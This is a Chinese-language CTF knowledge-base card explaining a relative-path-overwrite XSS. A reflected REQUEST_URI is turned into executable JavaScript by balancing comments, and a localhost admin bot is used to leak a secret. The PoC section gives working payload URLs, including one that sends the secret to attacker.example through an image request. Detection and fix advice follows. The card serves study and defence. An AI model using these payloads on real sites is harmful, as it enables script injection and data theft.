---
id: ctf-web-rpo-request-uri-html-comment-balance-localhost-bot-secret-exfil
title: RPO 反射 REQUEST_URI 把整页 HTML 当 JS：*/ 闭合页首 /* 注释、console.log(/*/ 借页尾 */ ) 收尾配平，URL 末尾补 / 防 * 被相对路径解析吃掉；反引号绕 htmlentities(ENT_QUOTES)、%2b 绕 urldecode、window.onload 等 DOM，向同机 bot 提交 localhost URL 以 127.0.0.1 回显 secret 后 img 外带
type: scenario
domain: ctf
path: ctf/web
technique: rpo-request-uri-reflected-html-comment-balance-js-exec-localhost-bot-secret-exfil
tags:
- ctf
- web
- xss
- rpo
- relative-path-overwrite
- request-uri
- html-comment
- javascript-context
- comment-balance
- htmlentities
- url-encoding
- template-literal
- dom-timing
- admin-bot
- localhost-loopback
- remote-addr
- exfil
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1450
  verified_at: '2026-12-21T02:48:24+08:00'
  notes: '已对照原文与 5 张图核对：REQUEST_URI 经 substr(0,500)+htmlentities(urldecode(),ENT_QUOTES) 回显进 HTML 注释；页首 /* 与页尾 ( Ex: !<>+-*/ ) 的注释配平（*/ 闭页首、console.log(/*/ 接页尾余下 ) 闭合）；URL 末尾补 / 防相对解析吃掉 *；反引号绕 ENT_QUOTES、%2b 绕 urldecode、window.onload 等 DOM（图 04 jquery/bootstrap 报 value of undefined 与 stylesheet MIME 警告一致）；bot 页提示 Chrome 与 http://localhost/（图 02）；最终 img 外带 payload 与原文一致（域与目录已用 attacker.example/<dir> 占位）；未复跑。'
url: /docs/ctf/web/ctf-web-rpo-request-uri-html-comment-balance-localhost-bot-secret-exfil/
draft: false
kb_aliases:
- RPO HTML 注释配平
- HTML 当 JS 注释配平 payload
- console.log(/*/ 注释闭合
- REQUEST_URI 回显 HTML 注释 RPO
- htmlentities ENT_QUOTES 反引号绕过
- urldecode 加号 %2b 绕过
- URL 末尾补斜杠防相对路径解析吃掉星号
- localhost bot 127.0.0.1 回显 secret
- RPO comment balance payload
- RPO 反射 REQUEST_URI 当 JS
---

## 一句话结论

页面用相对路径引用 `js/jquery.min.js` 等资源，并把 `htmlentities(urldecode($_SERVER['REQUEST_URI']), ENT_QUOTES)`（`substr(...,0,500)`）回显在 HTML 注释里；访问 `/index.php/<payload>` 时相对脚本请求落到 `/index.php/<payload>/js/jquery.min.js`，服务器仍返回整页 HTML 并被浏览器当 JS 执行（RPO）。只要页面首尾现成的注释结构能被「配平」——payload 以 `*/` 闭合页首署名注释里已打开的 `/*`，末尾用 `console.log(/*/` 重新打开块注释、由页尾注释 `( Ex: !<>+-*/ )` 里的 `*/` 收尾、剩下的 `)` 正好闭合 `console.log(`——整页 HTML 就成为合法 JS；再处理四个坑（URL 末尾补 `/` 防相对路径解析吃掉 `*`、`'` 被 ENT_QUOTES 转义改用反引号模板字符串、`+` 写 `%2b` 防 urldecode 变空格、注入点在 `<input>` 之前要包 `window.onload`），并把 `http://localhost/...` 的 URL 交给同机的管理员 bot 让 `REMOTE_ADDR` 为 `127.0.0.1` 从而回显 `$secret`，最后用 `img` 请求把第二个 `<input>` 的值外带。

## 原理

- **RPO（相对路径覆盖）前提**：`index.php` 用相对路径引用资源（`<link rel="stylesheet" href="css/bootstrap.min.css">`、`<script src="js/jquery.min.js">`、`<script src="js/bootstrap.min.js">`），且 PHP 走 PATH_INFO：`/index.php/<任意后缀>` 仍由同一个 `index.php` 处理、返回同一页面。浏览器按 URL 最后一个 `/` 切目录来解析相对引用，于是访问 `/index.php/<payload>/` 时 `js/jquery.min.js` 被解析成 `/index.php/<payload>/js/jquery.min.js`；该请求又落回 `index.php`，响应体是整页 HTML。缺 `X-Content-Type-Options: nosniff` 时 Chrome 对 `text/html` 的脚本响应只给 MIME 警告仍按 JS 执行（`<link>` 样式则被拒绝：`Refused to apply style ... MIME type ('text/html')`，不影响脚本）。
- **反射点与过滤**：`$uri = substr($_SERVER['REQUEST_URI'], 0, 500); echo "<!-- ... " . htmlentities(urldecode($uri), ENT_QUOTES) . " ... -->";`（变量名为示意）。`REQUEST_URI` 的路径部分先 `urldecode` 再 `htmlentities`，输出在一条 HTML 注释中。`htmlentities` 会把 `< > " ' &` 实体化，直接注入 `<script>` 或引号字符串都不可行；但整页被当 JS 解析时，这条 HTML 注释里可控的文本就是 JS 源码。
- **为什么能配成合法 JS（注释配平）**：
  - 页首（`<!DOCTYPE html>` 之前）有一段 HTML 注释，内容为 `/* * *  Power By <署名> * * *`：即一个 JS 块注释 `/*` 已经打开（首行 `<!--` 在 script 里是行注释被跳过，下一行 `/*` 生效）。
  - 页尾最后一条 HTML 注释 `<!-- ... ( Ex: !<>+-*/ )` 未闭合；其中 `!<>+-*/` 末尾的 `*/` 之后正好剩 ` )`。
  - 于是：payload 开头的 `*/` 闭合页首 `/*` 打开的块注释，其后的 `window.onload=...;console.log(` 变成可执行代码；`console.log(` 后紧跟 `/*` 重新进入块注释，这个块注释把后面所有 HTML（标签、`'`、`<` 等）全吞掉，直到页尾注释里的 `*/`；剩下 ` )` 正好把 `console.log(` 闭合 → `console.log( /* ... */ )`。整页 HTML 被 JS 解析器接受并执行注入的语句。（页面里的 `js/bootstrap.min.js` 也会以同样方式命中同一反射，重复执行无妨。）
- **为什么 URL 末尾要多补一个 `/`**：浏览器做相对解析时把 URL 最后一个 `/` 之后的内容全部丢掉再拼 `js/jquery.min.js`。若 payload 以 `console.log(/*` 结尾，最后一个 `/` 在 `/*` 里 → 请求变成 `.../console.log(/js/jquery.min.js`，反射回的 URI 中 `*` 消失，`/*` 开不了注释（`/js/jquery.min.js ...` 被当跨行正则字面量 → 语法错误）。写成 `console.log(/*/` 后，最后一个 `/` 在 `*` 之后，目录保留到 `/*/`，相对解析得 `.../console.log(/*/js/jquery.min.js`，反射出来仍是 `console.log(/*` 开注释，尾部 `js/jquery.min.js` 落在注释里。
- **绕过 `htmlentities(urldecode())`**：
  - `ENT_QUOTES` 把单/双引号转成实体 → JS 里不能写 `'...'`/`"..."`；改用反引号模板字面量（`` `img` ``、`` `input` ``、`` `http://attacker.example/` ``），`htmlentities` 不动反引号。最小验证弹窗也可不用引号：`alert(/x/)` 用正则字面量。
  - 输出前做了 `urldecode`：URL 里裸的 `+` 会被解成空格，所以字符串拼接的 `+` 必须写成 `%2b`（`urldecode` 后还原为 `+`）；`{` `}` 空格 反引号 等也分别用 `%7b` `%7d` `%20` `%60` 编码给出（解码后回显）。
  - `substr(...,0,500)` 限长：整段 payload 需控制在 500 字符内。
- **DOM 时序（window.onload）**：被当 JS 执行的「脚本」是 `<head>` 里 `<script src="js/jquery.min.js">` 的响应，其执行时机在页面解析到 `<head>` 时，正文的 `<input name='piece'>` 尚未进入 DOM → `document.getElementsByTagName('input')[1]` 为 `undefined`（控制台报 `Cannot read property 'value' of undefined`）。用 `window.onload = function(){ ... }` 把取值与外带推迟到整页加载完（input 顺序：`[0]` 是 `location`、`[1]` 是 `piece`）。
- **secret 的 127.0.0.1 条件与 bot**：`$loca = $_SERVER["REMOTE_ADDR"]; if ($loca === "127.0.0.1" || $loca === "::1") echo "<input name='piece' value='".$secret."' type='hidden'>"; else 占位串;`——secret 只在请求来自回环时回显。提交给 bot 的 URL 以 `http://localhost/<dir>/...` 开头：管理员 bot 与站点同机，Chrome 访问 localhost 时服务端看到的 `REMOTE_ADDR` 即 `127.0.0.1`，页面因此带上 secret 的 input；同一页面里的注入 JS 读取 `input[1].value`，`document.createElement(\`img\`)` + `img.src = \`http://attacker.example/\` + value`，`document.body.appendChild(img)` 发出 GET，攻击者在访问日志里拿到 secret。

## 触发条件

- 服务端对 `/入口.php/<任意后缀>` 仍返回同一页面（PATH_INFO / 重写），页面以相对路径引用 JS/CSS。
- 响应缺少 `X-Content-Type-Options: nosniff`，浏览器会把 `text/html` 响应当 JS 执行。
- 页面把 `REQUEST_URI` 经 `htmlentities(...)`（可带 `urldecode`）回显进 HTML 注释，且存在可配平的注释结构：执行点之前有未闭合的 JS 块注释 `/*`（如页首 HTML 注释里的署名块），之后有可用的 `*/` 与一个多余 `)`（如页尾注释末尾的 `*/ )`）。
- 关键数据（如 `$secret`）只在 `REMOTE_ADDR` 为 `127.0.0.1`/`::1` 时输出，而管理员 bot 与站点同机、允许访问 `http://localhost/...` URL。
- 攻击者能把 URL 提交给 bot（可能有验证码等人工环节，需手动带过）。

## 利用步骤

1. 看主页源码：页尾注释给了提示（`?debug`），带 `?debug` 访问由 `show_source(__FILE__)` 拿到 `index.php` 源码，确认：`REQUEST_URI` 回显进 HTML 注释的语句、`htmlentities(urldecode(...), ENT_QUOTES)` + `substr(...,0,500)`、`REMOTE_ADDR` 判断与 `$secret` 隐藏域、相对路径引用、`<input>` 顺序（location 在前、piece 在后）。
2. 找 bot 页面（`bot.php`）：输入 URL + 验证码，bot 用无头 Chrome 访问；页面提示应填 `http://localhost/...` 的地址 → bot 同机，`REMOTE_ADDR` 判断可被满足。
3. 验证 RPO：带目录/后缀访问 `/<dir>/index.php/<随便>/`，网络面板里 `js/jquery.min.js` 的请求变成 `/<dir>/index.php/<随便>/js/jquery.min.js` 且响应是整页 HTML（`<link>` 样式被 MIME 拒绝，脚本仍执行）。
4. 配平注释：先试 `/<dir>/index.php/*/alert(/x/);console.log(/*/`，弹窗即成功。
5. 写外带：`window.onload=function(){var img=document.createElement(\`img\`);img.src=\`http://attacker.example/\`%2bdocument.getElementsByTagName(\`input\`)[1].value;document.body.appendChild(img);};console.log(/*/`——`{` `}` 空格 反引号 逐个编码，`+` 用 `%2b`。
6. 把 `http://localhost/<dir>/index.php/*/<编码后的 payload>;console.log(/*/` 提交给 bot 并填验证码；在攻击者 HTTP 日志里看到路径带出 secret。

## PoC

```html
<!-- 页面骨架（省略无关内容；页首署名注释里有 /*，页尾注释末尾是 */ )） -->
<!--

/* * *  Power By <署名> * * *

-->
<!DOCTYPE html>
<html lang="en">
<head>
  <link rel="stylesheet" href="css/bootstrap.min.css">
  <script src="js/jquery.min.js"></script>
  <script src="js/bootstrap.min.js"></script>
</head>
<body>
<?php
$uri = substr($_SERVER['REQUEST_URI'], 0, 500);
echo "<!-- P/s: Your ... is " . htmlentities(urldecode($uri), ENT_QUOTES) . " , this is not ... -->";
$loca = $_SERVER["REMOTE_ADDR"];
echo "<input name='location' value='".$loca."' type='hidden'><br>";
if ($loca === "127.0.0.1" || $loca === "::1") {
    echo "<input name='piece' value='".$secret."' type='hidden'>";
} else {
    echo "<input name='piece' value='<占位串>' type='hidden'>";
}
// ... <form method="get"><input type="text" name="eat"><input type="submit"></form>
?>
</body>
</html>
<!-- ... ( Ex: !<>+-*/ )
```

```text
# 1) 最小验证：弹窗（alert 用正则字面量，不需要引号）
http://localhost/<dir>/index.php/*/alert(/x/);console.log(/*/

# 2) 完整外带（%7b={ %7d=} %20=空格 %60=` %2b=+）
http://localhost/<dir>/index.php/*/window.onload=function()%7bvar%20img=document.createElement(%60img%60);img.src=%60http://attacker.example/%60%2bdocument.getElementsByTagName(%60input%60)[1].value;document.body.appendChild(img);%7d;console.log(/*/

# 浏览器对 <script src="js/jquery.min.js"> 实际发出的请求（RPO 生效）：
#   http://localhost/<dir>/index.php/*/window.onload=function()...;console.log(/*/js/jquery.min.js
# 响应（整页 HTML）被当 JS 解析时等效为：
#   页首 /* 被 payload 开头的 */ 闭合
#   window.onload=function(){ ... }; console.log( /* ...后面所有 HTML... !<>+-*/ )
#   ↑ console.log( 开块注释                ↑ 页尾注释里的 */ 收尾，余下 ) 闭合 console.log(
```

## 变体与关联

- 关联：[[web-generic-xss-rpo-relative-path-overwrite]] —— RPO 机制卡（URL 重写把 HTML 当 JS、相对路径、nosniff 缺失；Demo2 用 404 页回显 URI，靠 `/…/` 正则字面量前缀 + `;…//` 收尾）。本卡是「页内自带 `/*` 与 `*/ )` 可配平」的另一条构造路线：`*/` 闭页首 + `console.log(/*/` 接页尾，另加 htmlentities(urldecode)、反引号、`%2b`、window.onload 与 bot/localhost 回显 secret 的完整链。
- 关联：[[web-generic-xss-js-double-reflection-syntax-rebalance-comment-stitch]] —— 同属「JS 语法配平 + 注释拼接」的 payload 构造思路（跨两次反射拼 `/*` 与 `*/`），可对照。
- 关联：[[ctf-web-relative-script-path-override-open-redirect-firefox-encoded-dot]] —— RPO + 开放重定向 + 编码点号的另一类相对脚本劫持。
- 关联：[[web-generic-xss-xhr-localhost-ip-allowlist-bypass-rce]]、[[ctf-web-stored-xss-admin-bot-param-pollution-raw-ip-auth-xhr-csrf]] —— 同属「用浏览器上下文满足 127.0.0.1/localhost 来源信任」的场景；本卡是直接让 bot 以 `http://localhost/` 访问使 `REMOTE_ADDR` 命中。
- 变体：页面没有现成可配平的注释结构时，可改走一般 RPO —— 让 404/错误页回显 URI，把 `/index.php/` 当正则字面量前缀、`;payload//` 收尾（见 [[web-generic-xss-rpo-relative-path-overwrite]]）。
- 边界：`substr(...,0,500)` 限长；`htmlentities(ENT_QUOTES)` 下不能出现 `'` `"` `<` `>` `&`；`urldecode` 下裸 `+` 变空格；资源改用绝对路径或 `<base href>`、响应带 `nosniff` 时 RPO 不成立。

## 检测与防御

- 检测：访问日志出现 `/index.php/*/`、`index.php/<含 %60 或 console.log 字面>` 之类异常 PATH_INFO；同一 URI 同时被作为页面和 `js/*.js` 子资源请求；`.js` URL 的响应体是整页 HTML；页面 HTML 中存在 `/*` 与 `*/ )` 之类可被拼接的注释序列。
- 修复（资源引用）：改用绝对路径 `/static/...` 或 `<base href="/">`；对 PATH_INFO/多余路径段做白名单与 404，不让 `/index.php/任意后缀` 命中同一页面。
- 修复（响应）：加 `X-Content-Type-Options: nosniff` 与正确的 `Content-Type`；不要把 `REQUEST_URI` 回显进页面（更不要进 HTML 注释或被当 JS 的响应）。
- 修复（反射点）：`htmlentities` 不等于 JS 上下文安全；`REQUEST_URI` 回显应按输出上下文做白名单/编码，避免 `urldecode` 后再 `htmlentities` 的组合。
- 修复（鉴权）：`REMOTE_ADDR` 为 `127.0.0.1` 只能作为网络层约束的补充，不能作为「本机才给 secret」的信任依据（反代、SSRF、同机 bot 都会命中）；敏感数据应走真正的认证授权。
- 加固（bot）：bot 与站点同机时，localhost 来源的请求不代表可信——不要给 `REMOTE_ADDR=127.0.0.1` 的请求回显秘密；bot 侧限制可访问的协议/主机并最小化权限。
